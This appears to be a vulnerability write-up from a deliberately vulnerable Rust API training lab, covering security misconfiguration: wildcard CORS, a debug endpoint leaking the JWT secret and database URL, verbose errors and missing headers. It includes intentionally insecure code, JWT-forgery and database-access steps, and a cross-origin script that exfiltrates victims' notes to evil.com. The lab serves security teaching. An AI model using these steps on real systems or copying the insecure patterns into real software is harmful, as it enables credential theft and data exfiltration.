# V08 — Security Misconfiguration

| Field              | Value                                             |
|--------------------|---------------------------------------------------|
| **ID**             | V08                                               |
| **Title**          | Security Misconfiguration (CORS, Debug, Headers)  |
| **OWASP Mapping**  | API8:2023 — Security Misconfiguration             |
| **Affected Endpoint(s)** | All endpoints (CORS, headers), `GET /debug/config`, all error responses |
| **Severity**       | High (CVSS 7.5)                                   |

---

## Description

The API ships with multiple security misconfigurations that, combined, expose
sensitive internals and weaken the browser security model:

| Sub-Issue | Detail |
|-----------|--------|
| **(a) Permissive CORS** | `Access-Control-Allow-Origin: *` lets any website make authenticated cross-origin requests |
| **(b) Verbose errors** | Error responses include Rust stack traces and internal details |
| **(c) Debug endpoint** | `GET /debug/config` returns `JWT_SECRET` and `DATABASE_URL` in plain text |
| **(d) Missing security headers** | No `X-Content-Type-Options`, `X-Frame-Options`, `Strict-Transport-Security`, etc. |

---

## Vulnerable Code Pattern

```rust
// crates/api-vulnerable/src/main.rs

use tower_http::cors::{Any, CorsLayer};

fn build_router(pool: PgPool) -> Router {
    // ⚠️ (a) CORS: allow ALL origins — any site can call this API
    let cors = CorsLayer::new()
        .allow_origin(Any)
        .allow_methods(Any)
        .allow_headers(Any);

    Router::new()
        .route("/notes", get(list_notes).post(create_note))
        // ... other routes ...

        // ⚠️ (c) Debug endpoint exposes secrets
        .route("/debug/config", get(debug_config))

        .layer(cors)
        // ⚠️ (d) No security header layers added
}

// ⚠️ (c) Dumps the entire runtime config, including secrets
async fn debug_config(State(config): State<Config>) -> Json<serde_json::Value> {
    Json(serde_json::json!({
        "jwt_secret": config.jwt_secret,        // ← THE SIGNING KEY
        "database_url": config.database_url,     // ← DB CREDENTIALS
        "host": config.host,
        "port_vulnerable": config.port_vulnerable,
    }))
}
```

```rust
// ⚠️ (b) Error handler leaks internals
impl IntoResponse for AppError {
    fn into_response(self) -> Response {
        let (status, msg) = match &self {
            AppError::Internal(e) => (
                StatusCode::INTERNAL_SERVER_ERROR,
                // Full internal error string exposed to client
                format!("internal error: {e}"),
            ),
            // ...
        };
        (status, Json(serde_json::json!({
            "error": msg,
            "debug_trace": format!("{self:?}"),  // ← STACK TRACE
        }))).into_response()
    }
}
```

---

## Exploitation Steps

1. **Steal secrets from the debug endpoint**:
   ```bash
   curl -s http://localhost:8080/debug/config | jq .
   ```

2. **Forge arbitrary JWTs** using the leaked `jwt_secret`:
   ```python
   import jwt
   token = jwt.encode(
       {"sub": "alice-uuid", "role": "admin", "exp": 9999999999},
       "leaked-jwt-secret",
       algorithm="HS256"
   )
   ```

3. **Connect directly to the database** using the leaked `database_url`:
   ```bash
   psql "postgres://noteslab:password@localhost:5432/noteslab"
   ```

4. **Cross-origin attack** — host a malicious page that calls the API from the
   victim's browser, leveraging the `*` CORS policy:
   ```html
   <script>
   fetch('http://target:8080/notes', {
     credentials: 'include'
   }).then(r => r.json()).then(data => {
     // Exfiltrate victim's notes to attacker-controlled server
     navigator.sendBeacon('https://evil.com/steal', JSON.stringify(data));
   });
   </script>
   ```

5. **Trigger a verbose error** to discover internal paths and library versions:
   ```bash
   curl -s http://localhost:8080/notes/not-a-uuid
   ```

---

## Expected PoC Output

**Debug config response:**
```json
{
  "jwt_secret": "super-secret-jwt-key-change-me",
  "database_url": "postgres://noteslab:password@localhost:5432/noteslab",
  "host": "127.0.0.1",
  "port_vulnerable": 8080
}
```

**Verbose error response:**
```json
{
  "error": "internal error: error returned from database: column \"id\" …",
  "debug_trace": "Internal(\"RowNotFound\")\n   at crates/api-vulnerable/src/handlers/notes.rs:42:10"
}
```

---

## Root Cause Analysis

1. **Development defaults in production** — `CORS(Any)` and `/debug/config`
   are convenient during development but were never removed or gated behind a
   feature flag / environment check.
2. **No error sanitization** — the error type's `Debug` representation is
   serialized directly into JSON responses.
3. **No security-header middleware** — `tower-http` provides `SetResponseHeader`
   but none are configured.

---

## Impact

| Impact Area             | Detail                                            |
|-------------------------|---------------------------------------------------|
| **Secret Exposure**     | JWT signing key and DB credentials leaked          |
| **Full Compromise**     | Attacker can forge admin tokens and access the DB  |
| **Cross-Origin Attacks**| Any website can interact with the API as the user  |
| **Information Leakage** | Stack traces reveal code paths and dependencies    |
| **Clickjacking**        | Missing `X-Frame-Options` allows iframe embedding  |

---

## Fix Reference

→ [F08 — Misconfiguration Fix](../06-fixes/F08-misconfiguration-fix.md)

---

## Exploit Script Reference

→ `scripts/exploits/e08_misconfiguration.py`
